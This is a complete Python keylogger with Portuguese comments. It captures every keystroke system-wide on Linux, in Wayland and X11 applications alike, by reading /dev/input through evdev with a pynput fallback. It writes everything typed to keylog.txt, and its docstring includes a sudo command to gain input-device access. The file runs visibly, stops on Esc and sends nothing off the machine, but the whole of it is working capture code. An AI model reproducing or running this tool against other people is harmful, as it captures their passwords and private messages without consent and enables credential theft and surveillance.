"""
Keylogger global (funciona em Wayland e X11).

Estratégia:
  1) evdev: lê direto de /dev/input — captura TODAS as teclas,
     inclusive em apps Wayland (VS Code, Firefox etc).
     Requer o usuário no grupo "input" (uma vez só):
         sudo usermod -aG input $USER
     e depois logar de novo (ou rodar "newgrp input" no terminal).
  2) pynput (X11/XWayland): fallback caso não haja permissão no /dev/input.

Parar: Ctrl+C ou Esc.
"""

import select
import time

ARQUIVO = "keylog.txt"

# ---------------------------------------------------------------- evdev ----

CTRLS_EV = {29, 97}        # KEY_LEFTCTRL, KEY_RIGHTCTRL
SHIFTS_EV = {42, 54}       # KEY_LEFTSHIFT, KEY_RIGHTSHIFT
# teclas que não são gravadas (modificadores e afins)
IGNORAR_EV = (CTRLS_EV | SHIFTS_EV |
              {56, 100,    # alt l/r
               58,         # caps lock
               69, 70,     # num lock / scroll lock
               125, 126,   # super/cmd l/r
               15})        # tab
# codes >= 256 são BTN_* (cliques do mouse) — ignorados no processo principal

# evdev code -> o que gravar (teclas especiais)
ESPECIAIS_EV = {
    14:  "[Key.backspace]",
    28:  "\n",                      # enter
    57:  " ",                       # espaço
    103: "[Key.up]",
    108: "[Key.down]",
    105: "[Key.left]",
    106: "[Key.right]",
    102: "[Key.home]",
    107: "[Key.end]",
    104: "[Key.pageup]",
    109: "[Key.pagedown]",
    110: "[Key.insert]",
    111: "[Key.delete]",
}


def _carregar_nomes():
    """Mapa inverso evdev: code -> nome ('KEY_F1' etc)."""
    import evdev.ecodes
    return {v: k for k, v in evdev.ecodes.ecodes.items()}


NOMES_EV = _carregar_nomes()

# mapa keycode -> char usando o keymap do X (layout br/ABNT2)
try:
    from Xlib import display as _xdisplay
    _xd = _xdisplay.Display()
except Exception:
    _xd = None


def _char_ev(code, shifted):
    """Retorna o caractere da tecla (evdev) ou None se for tecla especial."""
    if _xd is None:
        return None
    keysym = _xd.keycode_to_keysym(code + 8, 1 if shifted else 0)
    if keysym and (0x20 <= keysym < 0x7F or 0xA0 <= keysym < 0x100):
        return chr(keysym)   # ASCII + latin-1 (ç, ã, é...)
    return None


def rodar_evdev(arquivo):
    import evdev

    dispositivos = []
    for caminho in evdev.list_devices():
        try:
            d = evdev.InputDevice(caminho)
            caps = d.capabilities()
            # precisa ter EV_KEY (1) e um bom número de teclas (não é mouse)
            if 1 in caps and len(caps[1]) >= 10:
                dispositivos.append(d)
        except (OSError, PermissionError):
            pass
    if not dispositivos:
        raise PermissionError("nenhum teclado legível em /dev/input")

    estado = {"ctrl": False, "shift": False}
    ultimo = {}   # code -> (dispositivo, timestamp) p/ evitar duplicatas

    def processar(ev, d):
        code, value = ev.code, ev.value

        if value == 0:                       # tecla solta
            if code in CTRLS_EV:
                estado["ctrl"] = False
            if code in SHIFTS_EV:
                estado["shift"] = False
            return

        # keydown (1) ou repeat (2)
        anterior = ultimo.get(code)
        if anterior and anterior[0] is not d and time.monotonic() - anterior[1] < 0.04:
            return                           # mesmo evento vindo de outro dispositivo
        ultimo[code] = (d, time.monotonic())

        if code in CTRLS_EV:
            estado["ctrl"] = True
        if code in SHIFTS_EV:
            estado["shift"] = True

        if code == 1:                        # Esc encerra
            return False

        char = _char_ev(code, estado["shift"])
        if char is not None:
            arquivo.write(char)
            if estado["ctrl"] and char in ("c", "C"):
                return False                 # Ctrl+C encerra
        elif code in ESPECIAIS_EV:
            arquivo.write(ESPECIAIS_EV[code])
        elif code < 256 and code not in IGNORAR_EV:   # >= 256 = botão de mouse
            arquivo.write(f"[{NOMES_EV.get(code, 'KEY_' + str(code))}]")

        arquivo.flush()

    abertos = {d.fd: d for d in dispositivos}
    print(f"[evdev] escutando {len(abertos)} dispositivo(s) — Ctrl+C ou Esc para parar")
    while abertos:
        lidos, _, _ = select.select(list(abertos), [], [])
        for fd in lidos:
            d = abertos[fd]
            for ev in d.read():
                if ev.type == 1 and processar(ev, d) is False:
                    return


# ------------------------------------------------------------- pynput ------

def rodar_pynput(arquivo):
    from pynput import keyboard

    IGNORAR = {
        keyboard.Key.shift, keyboard.Key.shift_r, keyboard.Key.shift_l,
        keyboard.Key.ctrl, keyboard.Key.ctrl_r, keyboard.Key.ctrl_l,
        keyboard.Key.alt, keyboard.Key.alt_r, keyboard.Key.alt_l,
        keyboard.Key.caps_lock, keyboard.Key.cmd, keyboard.Key.tab,
    }
    CTRLS = {keyboard.Key.ctrl, keyboard.Key.ctrl_l, keyboard.Key.ctrl_r}
    estado = {"ctrl": False}

    def on_press(key):
        if key in CTRLS:
            estado["ctrl"] = True
        if key == keyboard.Key.esc:
            return False

        char = getattr(key, "char", None)
        if char is not None:
            arquivo.write(char)
            if estado["ctrl"] and char in ("c", "C", "\x03"):
                return False
        elif key == keyboard.Key.space:
            arquivo.write(" ")
        elif key == keyboard.Key.enter:
            arquivo.write("\n")
        elif key in IGNORAR:
            pass
        else:
            arquivo.write(f"[{key}]")
        arquivo.flush()

    def on_release(key):
        if key in CTRLS:
            estado["ctrl"] = False

    print("[pynput/X11] escutando — Ctrl+C ou Esc para parar")
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()


# ---------------------------------------------------------------- main -----

if __name__ == "__main__":
    # "w" = arquivo novo a cada execução (não acumula registros antigos)
    with open(ARQUIVO, "w", encoding="utf-8") as arquivo:
        try:
            rodar_evdev(arquivo)
        except (PermissionError, OSError) as erro:
            print(f"evdev indisponível ({erro}) — usando fallback pynput")
            rodar_pynput(arquivo)
        except KeyboardInterrupt:
            pass
    print("\nRegistro encerrado.")